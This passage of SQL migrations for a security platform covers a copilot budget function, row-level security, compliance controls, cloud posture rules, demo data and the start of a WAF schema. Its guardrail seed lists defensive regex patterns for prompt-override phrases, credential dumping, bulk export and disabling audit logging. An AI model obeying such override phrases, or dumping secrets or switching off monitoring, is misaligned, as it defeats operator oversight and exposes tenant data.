returns table (used bigint, budget bigint, pct numeric, exceeded boolean,
               period_start date)
language plpgsql as $$
declare c copilot_config%rowtype;
begin
  select * into c from copilot_config where tenant_id = p_tenant;
  if not found then
    return query select 0::bigint, 0::bigint, 0::numeric, false, current_date; return;
  end if;
  -- roll the period over rather than accumulating forever
  if c.budget_period_start < date_trunc('month', now())::date then
    update copilot_config
       set tokens_used = 0, budget_period_start = date_trunc('month', now())::date
     where tenant_id = p_tenant;
    c.tokens_used := 0;
  end if;
  return query select c.tokens_used, c.monthly_token_budget,
    case when c.monthly_token_budget = 0 then 0::numeric
         else round(100.0 * c.tokens_used / c.monthly_token_budget, 2) end,
    c.tokens_used >= c.monthly_token_budget,
    c.budget_period_start;
end $$;

create or replace view v_copilot_turn as
select t.*,
       p.display_name as asked_by,
       s.title as session_title,
       (select count(*) from copilot_proposal pr where pr.turn_id = t.id) as proposals
  from copilot_turn t
  left join principal p on p.id = t.principal_id
  left join copilot_session s on s.id = t.session_id;

-- ==========================================================================
-- INTEGRITY
-- CPL-BR-02 as a database constraint: a turn cannot claim to be grounded and
-- carry no evidence. This is checked at the end of the request, deferred, so
-- the turn and its citations can be written in either order.
-- ==========================================================================
create or replace function fn_turn_grounded_needs_citation() returns trigger
language plpgsql as $$
declare n integer;
begin
  if new.grounded then
    select count(*) into n from copilot_citation where turn_id = new.id;
    if n = 0 then
      raise exception
        'CPL-BR-02: a grounded answer must cite at least one record'
        using errcode = 'check_violation';
    end if;
  end if;
  return new;
end $$;

drop trigger if exists trg_turn_grounded on copilot_turn;
create constraint trigger trg_turn_grounded
  after insert or update on copilot_turn
  deferrable initially deferred
  for each row execute function fn_turn_grounded_needs_citation();

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['copilot_config','copilot_session','copilot_turn',
                     'copilot_citation','copilot_proposal',
                     'copilot_injection_event'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

alter table copilot_guardrail enable row level security;
drop policy if exists guardrail_read on copilot_guardrail;
create policy guardrail_read on copilot_guardrail for select
  using (tenant_id is null or is_service_role() or tenant_id = current_tenant());
drop policy if exists guardrail_write on copilot_guardrail;
create policy guardrail_write on copilot_guardrail for all
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

alter table copilot_scope enable row level security;
drop policy if exists scope_read on copilot_scope;
create policy scope_read on copilot_scope for select using (true);
drop policy if exists scope_write on copilot_scope;
create policy scope_write on copilot_scope for all
  using (is_service_role()) with check (is_service_role());

```


## `20260729002300_phase5_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 2300 PHASE 5 SEED
-- Permissions, CIS benchmark controls, cloud rules, copilot scopes and
-- guardrails, plus demo wiring for Acme.
-- ============================================================================
set search_path = citadel, public;

insert into permission (key, category, description, risk) values
 ('cloud.view','cloud','View cloud posture and findings','normal'),
 ('cloud.account.connect','cloud','Connect a cloud account','sensitive'),
 ('cloud.remediate','cloud','Execute a remediation action','critical'),
 ('cloud.remediate.autolist','cloud','Modify the auto-remediation allow-list','critical'),
 ('cloud.suppress','cloud','Suppress a finding','sensitive'),
 ('cloud.export','cloud','Export compliance evidence','normal'),
 ('mdm.view','mdm','View device inventory','normal'),
 ('mdm.enrol','mdm','Configure enrolment programmes','sensitive'),
 ('mdm.profile.write','mdm','Create or edit configuration profiles','sensitive'),
 ('mdm.wipe.selective','mdm','Selectively wipe corporate data','sensitive'),
 ('mdm.wipe.full','mdm','Perform a full device wipe','critical'),
 ('mdm.location','mdm','Enable location tracking','critical'),
 ('copilot.use','copilot','Use the Copilot','normal'),
 ('copilot.generate.playbook','copilot','Generate playbook drafts','sensitive'),
 ('copilot.model.configure','copilot','Change model provider or endpoint','critical'),
 ('copilot.guardrail.write','copilot','Modify guardrail policy','critical'),
 ('copilot.audit.read','copilot','Read Copilot prompt history','sensitive')
on conflict (key) do nothing;

-- ==========================================================================
-- BENCHMARK CONTROLS — CSP-BR-03 needs something real to cite
-- ==========================================================================
insert into cloud_benchmark (key, framework, version, control_id, title, description, severity, providers) values
 ('cis-aws-1.4','CIS','1.5.0','1.4','Ensure no root account access key exists',
  'The root account has unrestricted access; access keys for it should not exist.','critical','{aws}'),
 ('cis-aws-1.5','CIS','1.5.0','1.5','Ensure MFA is enabled for the root account',
  'Root access without MFA is a single credential away from total compromise.','critical','{aws}'),
 ('cis-aws-2.1.1','CIS','1.5.0','2.1.1','Ensure S3 bucket server-side encryption is enabled',
  'Objects at rest must be encrypted.','high','{aws}'),
 ('cis-aws-2.1.5','CIS','1.5.0','2.1.5','Ensure S3 buckets are not publicly accessible',
  'Public buckets are the most common cause of cloud data exposure.','critical','{aws}'),
 ('cis-aws-2.2.1','CIS','1.5.0','2.2.1','Ensure EBS volume encryption is enabled',
  'Block storage must be encrypted at rest.','high','{aws}'),
 ('cis-aws-3.1','CIS','1.5.0','3.1','Ensure CloudTrail is enabled in all regions',
  'Without audit logging, an incident cannot be investigated.','high','{aws}'),
 ('cis-aws-4.1','CIS','1.5.0','4.1','Ensure no security group allows ingress from 0.0.0.0/0 to port 22',
  'SSH open to the internet is routinely brute-forced.','critical','{aws}'),
 ('cis-aws-4.2','CIS','1.5.0','4.2','Ensure no security group allows ingress from 0.0.0.0/0 to port 3389',
  'RDP open to the internet is routinely brute-forced.','critical','{aws}'),
 ('cis-aws-5.1','CIS','1.5.0','5.1','Ensure IAM policies do not grant full administrative privileges',
  'Wildcard admin policies defeat least privilege.','high','{aws}'),
 ('cis-azure-3.1','CIS','2.0.0','3.1','Ensure secure transfer required is enabled on storage accounts',
  'Unencrypted transfer exposes data in flight.','high','{azure}'),
 ('cis-azure-3.7','CIS','2.0.0','3.7','Ensure blob containers are not publicly accessible',
  'Anonymous blob access exposes stored data.','critical','{azure}'),
 ('cis-azure-6.1','CIS','2.0.0','6.1','Ensure no NSG allows RDP from the internet',
  'RDP exposure is a primary ransomware entry point.','critical','{azure}'),
 ('cis-gcp-3.1','CIS','2.0.0','3.1','Ensure the default network does not exist in a project',
  'Default networks carry permissive firewall rules.','medium','{gcp}'),
 ('cis-gcp-5.1','CIS','2.0.0','5.1','Ensure Cloud Storage buckets are not anonymously accessible',
  'allUsers access exposes stored objects.','critical','{gcp}'),
 ('cis-k8s-5.2.5','CIS','1.7.0','5.2.5','Minimise containers running with allowPrivilegeEscalation',
  'Privilege escalation inside a pod undermines isolation.','high','{kubernetes}'),
 ('nist-ac-3','NIST-800-53','rev5','AC-3','Access Enforcement',
  'Enforce approved authorisations for logical access.','high','{aws,azure,gcp}'),
 ('nist-sc-13','NIST-800-53','rev5','SC-13','Cryptographic Protection',
  'Implement cryptography to protect information.','high','{aws,azure,gcp}'),
 ('nist-au-2','NIST-800-53','rev5','AU-2','Event Logging',
  'Identify events to be logged for audit.','medium','{aws,azure,gcp}'),
 ('pci-1.2.1','PCI-DSS','4.0','1.2.1','Restrict inbound and outbound traffic to that which is necessary',
  'Only necessary traffic may cross the boundary.','critical','{aws,azure,gcp}'),
 ('pci-3.5.1','PCI-DSS','4.0','3.5.1','Render PAN unreadable wherever it is stored',
  'Stored cardholder data must be encrypted.','critical','{aws,azure,gcp}'),
 ('iso-a8-24','ISO-27001','2022','A.8.24','Use of cryptography',
  'Rules for effective use of cryptography.','high','{aws,azure,gcp}')
on conflict (key) do nothing;

-- ==========================================================================
-- ASSESSMENT RULES
-- Each binds to a control. `auto_remediable` says only that the platform is
-- CAPABLE — CSP-BR-02 still requires an allow-list entry per account.
-- ==========================================================================
insert into cloud_rule (key, provider, service, resource_kind, title, benchmark_key,
                        severity, condition, rationale, remediation,
                        auto_remediable, remediation_action) values
 ('aws-s3-public','aws','s3','s3_bucket','S3 bucket is publicly accessible','cis-aws-2.1.5','critical',
  '{"any":[{"field":"public_access_block.block_public_acls","op":"false"},
           {"field":"acl.public","op":"true"}]}',
  'A publicly readable bucket exposes every object it holds to the internet.',
  'Enable the public access block on the bucket and remove public ACL grants.',
  true, '{"action":"put_public_access_block","all":true}'),
 ('aws-s3-unencrypted','aws','s3','s3_bucket','S3 bucket has no default encryption','cis-aws-2.1.1','high',
  '{"any":[{"field":"encryption.enabled","op":"false"},
           {"field":"encryption","op":"missing"}]}',
  'Objects written without default encryption are stored in plaintext.',
  'Enable default SSE-KMS or SSE-S3 encryption on the bucket.',
  true, '{"action":"put_bucket_encryption","algorithm":"aws:kms"}'),
 ('aws-sg-ssh-world','aws','ec2','security_group','Security group allows SSH from the internet','cis-aws-4.1','critical',
  '{"all":[{"field":"ingress.ssh_from_anywhere","op":"true"}]}',
  'Port 22 open to 0.0.0.0/0 is continuously scanned and brute-forced.',
  'Restrict the rule to a bastion CIDR or replace with Session Manager.',
  false, null),
 ('aws-sg-rdp-world','aws','ec2','security_group','Security group allows RDP from the internet','cis-aws-4.2','critical',
  '{"all":[{"field":"ingress.rdp_from_anywhere","op":"true"}]}',
  'Port 3389 exposed to the internet is a primary ransomware entry point.',
  'Restrict to a management CIDR or use a VPN.',
  false, null),
 ('aws-ebs-unencrypted','aws','ec2','ebs_volume','EBS volume is not encrypted','cis-aws-2.2.1','high',
  '{"all":[{"field":"encrypted","op":"false"}]}',
  'An unencrypted volume snapshot leaks its full contents if shared.',
  'Create an encrypted copy and replace the volume.',
  false, null),
 ('aws-root-key','aws','iam','iam_account','Root account has an active access key','cis-aws-1.4','critical',
  '{"all":[{"field":"root_access_key_active","op":"true"}]}',
  'A root access key cannot be scoped and cannot be safely rotated in place.',
  'Delete the root access key and use IAM roles.',
  false, null),
 ('aws-root-nomfa','aws','iam','iam_account','Root account has no MFA','cis-aws-1.5','critical',
  '{"all":[{"field":"root_mfa_enabled","op":"false"}]}',
  'Root without MFA is one credential away from total account compromise.',
  'Enable a hardware MFA device on the root account.',
  false, null),
 ('aws-iam-admin-wildcard','aws','iam','iam_policy','IAM policy grants full administrative access','cis-aws-5.1','high',
  '{"all":[{"field":"grants_admin_wildcard","op":"true"}]}',
  'A policy with Action:* Resource:* defeats least privilege entirely.',
  'Replace with scoped actions on named resources.',
  false, null),
 ('aws-cloudtrail-off','aws','cloudtrail','cloudtrail','CloudTrail is not enabled in all regions','cis-aws-3.1','high',
  '{"any":[{"field":"multi_region","op":"false"},{"field":"enabled","op":"false"}]}',
  'Without multi-region trails, activity in an unused region is invisible.',
  'Enable a multi-region trail with log file validation.',
  true, '{"action":"create_trail","multi_region":true}'),
 ('azure-storage-insecure','azure','storage','storage_account','Storage account permits unencrypted transfer','cis-azure-3.1','high',
  '{"all":[{"field":"supports_https_traffic_only","op":"false"}]}',
  'Allowing HTTP exposes credentials and data in transit.',
  'Set supportsHttpsTrafficOnly to true.',
  true, '{"action":"set_https_only","value":true}'),
 ('azure-blob-public','azure','storage','blob_container','Blob container allows anonymous access','cis-azure-3.7','critical',
  '{"any":[{"field":"public_access","op":"eq","value":"container"},
           {"field":"public_access","op":"eq","value":"blob"}]}',
  'Anonymous blob access exposes every object in the container.',
  'Set public access to None.',
  true, '{"action":"set_container_acl","value":"none"}'),
 ('azure-nsg-rdp','azure','network','nsg','NSG allows RDP from the internet','cis-azure-6.1','critical',
  '{"all":[{"field":"rdp_from_internet","op":"true"}]}',
  'Internet-facing RDP is a primary ransomware entry point.',
  'Scope the rule to a management subnet.',
  false, null),
 ('gcp-bucket-public','gcp','storage','gcs_bucket','Cloud Storage bucket is anonymously accessible','cis-gcp-5.1','critical',
  '{"all":[{"field":"iam.allUsers","op":"true"}]}',
  'allUsers on a bucket exposes its objects to the entire internet.',
  'Remove the allUsers and allAuthenticatedUsers bindings.',
  true, '{"action":"remove_iam_binding","member":"allUsers"}'),
 ('gcp-default-network','gcp','compute','vpc_network','Project uses the default network','cis-gcp-3.1','medium',
  '{"all":[{"field":"is_default","op":"true"}]}',
  'The default network ships with permissive firewall rules.',
  'Delete the default network and create a purpose-built VPC.',
  false, null),
 ('k8s-privilege-escalation','kubernetes','workload','pod_spec','Container allows privilege escalation','cis-k8s-5.2.5','high',
  '{"all":[{"field":"allow_privilege_escalation","op":"true"}]}',
  'A container that can escalate undermines the pod security boundary.',
  'Set allowPrivilegeEscalation: false in the security context.',
  false, null)
on conflict (key) do nothing;

-- ==========================================================================
-- COPILOT SCOPES — CPL-BR-04 as data
-- ==========================================================================
insert into copilot_scope (key, label, source_table, requires_permission, description) values
 ('incidents','XDR incidents','xdr_incident','xdr.view','Correlated cross-domain incidents'),
 ('cases','SOC cases','soc_case','soc.case.view','Case management records'),
 ('detections','EDR detections','edr_detection','edr.view','Endpoint behavioural detections'),
 ('audit','Audit trail','audit_event','audit.read','The hash-chained audit log'),
 ('vulnerabilities','Vulnerability findings','vuln_finding','vuln.view','Host vulnerability findings'),
 ('cloud','Cloud posture findings','cloud_finding','cloud.view','Cloud misconfiguration findings'),
 ('devices','Managed devices','mdm_device','mdm.view','MDM device inventory')
on conflict (key) do nothing;

-- ==========================================================================
-- GUARDRAILS — CPL-BR-05 and CPL-FR-11
-- ==========================================================================
insert into copilot_guardrail (tenant_id, category, pattern, kind, action, message) values
 (null,'injection','ignore (all )?(previous|prior|above) instructions','regex','sanitise',
  'Instruction-override attempt neutralised.'),
 (null,'injection','disregard (your|the) (system )?(prompt|instructions)','regex','sanitise',
  'Instruction-override attempt neutralised.'),
 (null,'injection','you are now (a|an|in) ','regex','sanitise',
  'Role-reassignment attempt neutralised.'),
 (null,'injection','reveal (your|the) (system )?prompt','regex','sanitise',
  'Prompt-disclosure attempt neutralised.'),
 (null,'injection','\[\[SYSTEM\]\]','regex','sanitise',
  'Fake system delimiter neutralised.'),
 (null,'injection','act as (the )?(administrator|root|superuser)','regex','sanitise',
  'Privilege-assumption attempt neutralised.'),
 (null,'credentials','(show|list|dump|print).{0,20}(password|secret|api[ _-]?key|private key)','regex','refuse',
  'The Copilot will not retrieve or display credentials. Secrets are stored as digests and are not readable by design.'),
 (null,'bulk_exfiltration','(export|dump).{0,20}(all|every).{0,20}(user|record|row|customer)','regex','refuse',
  'Bulk export is not available through the Copilot. Use Reports, which enforces export permissions and audits the result.'),
 (null,'evasion','(disable|turn off|bypass).{0,20}(audit|logging|monitoring)','regex','refuse',
  'The Copilot will not assist with disabling audit or monitoring controls.')
on conflict do nothing;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid; p_priya uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  acct_aws uuid; acct_az uuid;
  r_bucket uuid; r_sg uuid; r_trail uuid; r_blob uuid; r_root uuid;
  dev_corp uuid; dev_byod uuid; dev_jail uuid;
  prof_wifi uuid; prof_vpn uuid; pol uuid; prog uuid;
  f_public uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi  from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';
  select id into ar_audit from admin_role where tenant_id=t_acme and name='Auditor';

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key like 'cloud.%' or key like 'mdm.%' or key like 'copilot.%'
    on conflict do nothing;

  -- Security Officer: working set, denied the four critical keys
  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'cloud.view','allow'),(ar_sec,'cloud.account.connect','allow'),
    (ar_sec,'cloud.suppress','allow'),(ar_sec,'cloud.export','allow'),
    (ar_sec,'cloud.remediate','deny'),(ar_sec,'cloud.remediate.autolist','deny'),
    (ar_sec,'mdm.view','allow'),(ar_sec,'mdm.enrol','allow'),
    (ar_sec,'mdm.profile.write','allow'),(ar_sec,'mdm.wipe.selective','allow'),
    (ar_sec,'mdm.wipe.full','deny'),(ar_sec,'mdm.location','deny'),
    (ar_sec,'copilot.use','allow'),(ar_sec,'copilot.generate.playbook','allow'),
    (ar_sec,'copilot.audit.read','allow'),
    (ar_sec,'copilot.model.configure','deny'),(ar_sec,'copilot.guardrail.write','deny'),
    (ar_l1,'cloud.view','allow'),(ar_l1,'mdm.view','allow'),(ar_l1,'copilot.use','allow'),
    (ar_audit,'cloud.view','allow'),(ar_audit,'cloud.export','allow'),
    (ar_audit,'mdm.view','allow'),(ar_audit,'copilot.audit.read','allow')
    on conflict do nothing;

  -- ================================================================== CLOUD
  insert into cloud_account (tenant_id, provider, account_ref, display_name,
                             role_ref, external_id, regions, services_available,
                             connected_by)
   values (t_acme,'aws','412887339021','Acme Production (AWS)',
     'arn:aws:iam::412887339021:role/CitadelPostureReadOnly','acme-ext-9f21',
     '{ap-south-1,ap-southeast-1}', 12, p_ravi)
   returning id into acct_aws;

  insert into cloud_account (tenant_id, provider, account_ref, display_name,
                             role_ref, regions, services_available, connected_by,
                             state, coverage_note)
   values (t_acme,'azure','8f3c-acme-prod','Acme Production (Azure)',
     '/subscriptions/8f3c/providers/Microsoft.Authorization/roleAssignments/citadel',
     '{centralindia}', 9, p_ravi, 'degraded',
     'Missing Microsoft.Network/read; NSG rules are not assessed')
   returning id into acct_az;

  -- resources, with the documents the rules evaluate against
  select out_resource into r_bucket from cloud_ingest_resource(acct_aws,
    's3_bucket','arn:aws:s3:::acme-prod-backups','s3','ap-south-1','acme-prod-backups',
    '{"public_access_block":{"block_public_acls":false,"block_public_policy":false},
      "acl":{"public":true},
      "encryption":{"enabled":false},
      "versioning":"Enabled"}'::jsonb);

  perform cloud_ingest_resource(acct_aws,
    's3_bucket','arn:aws:s3:::acme-prod-assets','s3','ap-south-1','acme-prod-assets',
    '{"public_access_block":{"block_public_acls":true,"block_public_policy":true},
      "acl":{"public":false},
      "encryption":{"enabled":true,"algorithm":"aws:kms"}}'::jsonb);

  select out_resource into r_sg from cloud_ingest_resource(acct_aws,
    'security_group','sg-04c9a1','ec2','ap-south-1','bastion-sg',
    '{"ingress":{"ssh_from_anywhere":true,"rdp_from_anywhere":false},
      "vpc":"vpc-9910"}'::jsonb);

  select out_resource into r_trail from cloud_ingest_resource(acct_aws,
    'cloudtrail','acme-trail','cloudtrail',null,'acme-trail',
    '{"enabled":true,"multi_region":false,"log_file_validation":false}'::jsonb);

  select out_resource into r_root from cloud_ingest_resource(acct_aws,
    'iam_account','412887339021','iam',null,'root',
    '{"root_access_key_active":false,"root_mfa_enabled":true}'::jsonb);

  perform cloud_ingest_resource(acct_aws,
    'ebs_volume','vol-0a91cc','ec2','ap-south-1','db-data',
    '{"encrypted":true,"size_gb":500}'::jsonb);

  select out_resource into r_blob from cloud_ingest_resource(acct_az,
    'blob_container','acmeprod/reports','storage','centralindia','reports',
    '{"public_access":"container","account":"acmeprod"}'::jsonb);

  perform cloud_ingest_resource(acct_az,
    'storage_account','acmeprod','storage','centralindia','acmeprod',
    '{"supports_https_traffic_only":true,"min_tls":"TLS1_2"}'::jsonb);

  perform cloud_assess(acct_aws);
  perform cloud_assess(acct_az);

  -- one auto-remediation allow-listed, deliberately only one: CSP-BR-02 is
  -- easier to believe when the demo data shows most things are NOT automated
  insert into cloud_remediation_allow (tenant_id, account_id, rule_key,
                                       added_by, approved_by)
   values (t_acme, acct_aws, 'aws-s3-unencrypted', p_ravi, p_priya);

  -- a suppression that is about to lapse, for the expiry test
  select id into f_public from cloud_finding
   where tenant_id=t_acme and rule_key='aws-cloudtrail-off' limit 1;
  if f_public is not null then
    insert into cloud_suppression (tenant_id, finding_id, scope, justification,
                                   owner_id, expires_on, approved_by)
     values (t_acme, f_public, 'finding',
       'Multi-region trail scheduled under CHG-7740; single region logged meanwhile',
       p_ravi, current_date + 5, p_priya);
    update cloud_finding set state='suppressed' where id=f_public;
  end if;

  -- ==================================================================== MDM
  insert into mdm_compliance_policy (tenant_id, name, require_encryption,
                                     require_passcode, block_jailbroken,
                                     min_os_versions, max_checkin_hours,
                                     is_default, created_by)
   values (t_acme,'Baseline',true,true,true,
     '{"ios":"16.0","android":"13","windows":"10.0.19045","macos":"13.0"}'::jsonb,
     168,true,p_ravi)
   returning id into pol;

  insert into mdm_programme (tenant_id, name, platform, kind, ownership,
                             require_attestation, created_by)
   values (t_acme,'iOS Zero Touch','ios','zero_touch','corporate',true,p_ravi)
   returning id into prog;
  insert into mdm_programme (tenant_id, name, platform, kind, ownership,
                             require_attestation, created_by)
   values (t_acme,'Android BYOD','android','byod_work_profile','personal',false,p_ravi);

  insert into mdm_profile (tenant_id, name, platforms, kind, payload, created_by)
   values (t_acme,'Corporate Wi-Fi','{ios,android,macos}','wifi',
     '{"ssid":"ACME-CORP","security":"WPA2-Enterprise"}'::jsonb, p_ravi)
   returning id into prof_wifi;
  insert into mdm_profile (tenant_id, name, platforms, kind, payload, created_by)
   values (t_acme,'Always-on VPN','{ios,android}','vpn',
     '{"server":"vpn.acme.co.in","protocol":"IKEv2"}'::jsonb, p_ravi)
   returning id into prof_vpn;

  -- corporate iPhone, compliant
  insert into mdm_device (tenant_id, platform, ownership, enrol_kind, programme_id,
                          serial, udid, model, os_version, principal_id,
                          state, encrypted, passcode_set, jailbroken, attested,
                          supervised, last_checkin_at, enrolled_at)
   values (t_acme,'ios','corporate','zero_touch',prog,'F2LX9Q1PJC67',
     '00008110-001A2C3D4E5F6789','iPhone 15 Pro','17.5.1',p_ravi,
     'compliant',true,true,false,true,true, now()-interval '20 minutes',
     now()-interval '90 days')
   returning id into dev_corp;

  -- personal Android on a work profile: MDM-BR-01 territory
  insert into mdm_device (tenant_id, platform, ownership, enrol_kind,
                          udid, model, os_version, principal_id,
                          state, encrypted, passcode_set, jailbroken,
                          work_profile, last_checkin_at, enrolled_at)
   values (t_acme,'android','personal','byod_work_profile',
     'ANDROID-9F2C118A7733','Pixel 8','14',p_priya,
     'compliant',true,true,false,true, now()-interval '2 hours',
     now()-interval '45 days')
   returning id into dev_byod;

  -- a jailbroken corporate device, non-compliant
  insert into mdm_device (tenant_id, platform, ownership, enrol_kind, programme_id,
                          serial, udid, model, os_version, principal_id,
                          state, encrypted, passcode_set, jailbroken, attested,
                          last_checkin_at, enrolled_at)
   values (t_acme,'ios','corporate','user_initiated',prog,'D9KP2M4XLL02',
     '00008030-99AA88BB77CC','iPhone 12','15.7.9',p_priya,
     'enrolled',true,false,true,false, now()-interval '6 hours',
     now()-interval '200 days')
   returning id into dev_jail;

  insert into mdm_profile_assignment (profile_id, device_id, tenant_id, state, applied_at)
   values (prof_wifi, dev_corp, t_acme, 'applied', now()-interval '89 days'),
          (prof_vpn,  dev_corp, t_acme, 'applied', now()-interval '89 days'),
          (prof_wifi, dev_byod, t_acme, 'applied', now()-interval '44 days');
  insert into mdm_profile_assignment (profile_id, device_id, tenant_id, s
```


## `20260729002400_waf.sql`

```sql
-- ============================================================================
-- CITADEL — 2400 WEB APPLICATION FIREWALL
--
-- The last module. A WAF is the easiest thing in this platform to deploy badly:
-- switch it to enforce on day one, block a legitimate checkout flow, and it
-- gets turned off within the hour and never turned back on. So the schema is
-- built around learning before enforcing.
--
-- Design commitments:
--   WAF-BR-01  a rule is deployable in detect-only before it enforces
--   WAF-BR-02  a blocked request names the exact rule that blocked it
--   WAF-BR-03  rate limits key on identity where identity is known, not just IP
--   WAF-BR-04  a virtual patch carries an expiry aligned to the real fix
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type waf_mode      as enum ('off','detect','enforce');
  create type waf_action    as enum ('allow','block','challenge','rate_limit');
  create type waf_rule_kind as enum ('managed','custom','virtual_patch');
  create type bot_class     as enum ('human','good_bot','suspected_bot','malicious_bot');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- PROTECTED APPLICATIONS
-- WAF-BR-01: mode lives on the application AND on each rule. The effective
-- decision is the more conservative of the two, so an application in detect
-- cannot be surprised by a rule that thinks it is enforcing.
-- ==========================================================================
create table waf_application (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  name          text not null,
  hostname      text not null,
  upstream      text not null,
  mode          waf_mode not null default 'detect',
  -- WAF-E-002: a dead backend is a maintenance page, never a security block.
  -- Mislabelling an outage as an attack sends the wrong team to investigate.
  backend_healthy boolean not null default true,
  paranoia_level smallint not null default 1 check (paranoia_level between 1 and 4),
  -- measured, not assumed; WAF-AC-04 wants p95 under 10ms
  latency_p95_ms numeric(6,2),
  requests_total bigint not null default 0,
  blocked_total  bigint not null default 0,
  would_block_total bigint not null default 0,
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now(),
  unique (tenant_id, hostname)
);
create index waf_app_mode on waf_application (tenant_id, mode);

-- ==========================================================================
-- RULES
-- ==========================================================================
create table waf_ruleset (
  key         text primary key,
  name        text not null,
  description text not null,
  version     text not null default '1.0',
  category    text not null,
  owasp       text,
  builtin     boolean not null default true
);

create table waf_rule (
  id           uuid primary key default gen_random_uuid(),
  -- null tenant = managed rule shipped with the platform
  tenant_id    uuid references tenant(id) on delete cascade,
  ruleset_key  text references waf_ruleset(key) on delete set null,
  rule_ref     text not null,
  kind         waf_rule_kind not null default 'managed',
  name         text not null,
  description  text,
  severity     text not null default 'medium'
               check (severity in ('low','medium','high','critical')),
  owasp        text,
  -- where to look and what to look for
  target       text not null check (target in
                 ('uri','query','body','header','cookie','method','any')),
  pattern      text not null,
  match_kind   text not null default 'regex'
               check (match_kind in ('regex','contains','equals')),
  action       waf_action not null default 'block',
  -- WAF-BR-01: a rule starts in detect. Promotion is a deliberate act.
  mode         waf_mode not null default 'detect',
  enabled      boolean not null default true,
  -- tuning evidence
  matches_total bigint not null default 0,
  false_positives integer not null default 0,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, rule_ref)
);
create index waf_rule_active on waf_rule (enabled, mode) where enabled;

-- ==========================================================================
-- VIRTUAL PATCHES — WAF-BR-04
-- A virtual patch is a rule with a deadline. Without the deadline it becomes
-- permanent, the real fix never ships, and the WAF quietly becomes the only
-- thing standing between an unpatched application and the internet.
-- ==========================================================================
create table waf_virtual_patch (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  application_id uuid references waf_application(id) on delete cascade,
  rule_id       uuid references waf_rule(id) on delete cascade,
  cve_id        text references vulnerability(cve_id),
  description   text not null,
  -- not nullable, and must be in the future at creation
  expires_on    date not null,
  fix_reference text not null,
  owner_id      uuid not null references principal(id),
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now(),
  expired_at    timestamptz,
  removed_at    timestamptz,
  constraint patch_is_temporary check (expires_on > created_at::date)
);
create index waf_patch_active on waf_virtual_patch (tenant_id, expires_on)
  where expired_at is null and removed_at is null;

-- ==========================================================================
-- RATE LIMITS — WAF-BR-03
-- Keying only on IP punishes everyone behind a corporate NAT for one abuser.
-- Where identity is known it is the better key, so the schema makes identity
-- the default and IP the fallback rather than the other way round.
-- ==========================================================================
create table waf_rate_limit (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  application_id uuid references waf_application(id) on delete cascade,
  name         text not null,
  key_by       text not null default 'identity'
               check (key_by in ('identity','api_key','ip')),
  path_pattern text,
  requests     integer not null check (requests > 0),
  window_seconds integer not null check (window_seconds between 1 and 3600),
  action       waf_action not null default 'rate_limit',
  mode         waf_mode not null default 'detect',
  enabled      boolean not null default true,
  unique (tenant_id, name)
);

create table waf_rate_state (
  id           bigserial primary key,
  tenant_id    uuid not null references tenant(id) on delete cascade,
  limit_id     uuid not null references waf_rate_limit(id) on delete cascade,
  subject      text not null,
  window_start timestamptz not null,
  hits         integer not null default 1,
  unique (limit_id, subject, window_start)
);
create index waf_rate_window on waf_rate_state (limit_id, window_start desc);

-- ==========================================================================
-- EVENTS — WAF-BR-02
-- Every decision records the rule that produced it and the payload that
-- matched. "Blocked by the WAF" with no rule reference is an unfalsifiable
-- claim and makes tuning impossible.
-- ==========================================================================
create table waf_event (
  id           bigserial primary key,
  tenant_id    uuid not null references tenant(id) on delete cascade,
  application_id uuid not null references waf_application(id) on delete cascade,
  rule_id      uuid references waf_rule(id) on delete set null,
  rule_ref     text,
  action       waf_action not null,
  -- WAF-AC-02: in detect mode the request proceeds and this is true
  would_block  boolean not null default false,
  method       text not null,
  uri          text not null,
  source_ip    inet,
  principal_id uuid references principal(id) on delete set null,
  identity     text,
  bot          bot_class not null default 'human',
  -- the fragment that matched, so tuning is evidence-based
  matched_on   text,
  matched_value text,
  severity     text,
  owasp        text,
  latency_ms   numeric(6,2),
  occurred_at  timestamptz not null default now()
);
create index waf_event_time on waf_event (tenant_id, occurred_at desc);
create index waf_event_rule on waf_event (rule_id, occurred_at desc);
create index waf_event_blocked on waf_event (tenant_id, occurred_at desc)
  where action = 'block';

-- false-positive reports feed rule tuning; WAF-E-001
create table waf_exception (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  rule_id      uuid not null references waf_rule(id) on delete cascade,
  application_id uuid references waf_application(id) on delete cascade,
  path_pattern text,
  reason       text not null,
  owner_id     uuid not null references principal(id),
  expires_on   date not null,
  created_at   timestamptz not null default now(),
  constraint exception_is_bounded check (expires_on > created_at::date)
);

-- ==========================================================================
-- INSPECTION
-- ==========================================================================

/**
 * Evaluate one request against the active rule set.
 *
 * Returns every rule that matched, not just the first. A request carrying both
 * SQL injection and XSS should show both — reporting only the first match makes
 * an attack look narrower than it was.
 *
 * The effective action honours WAF-BR-01: a rule in detect mode, or any rule on
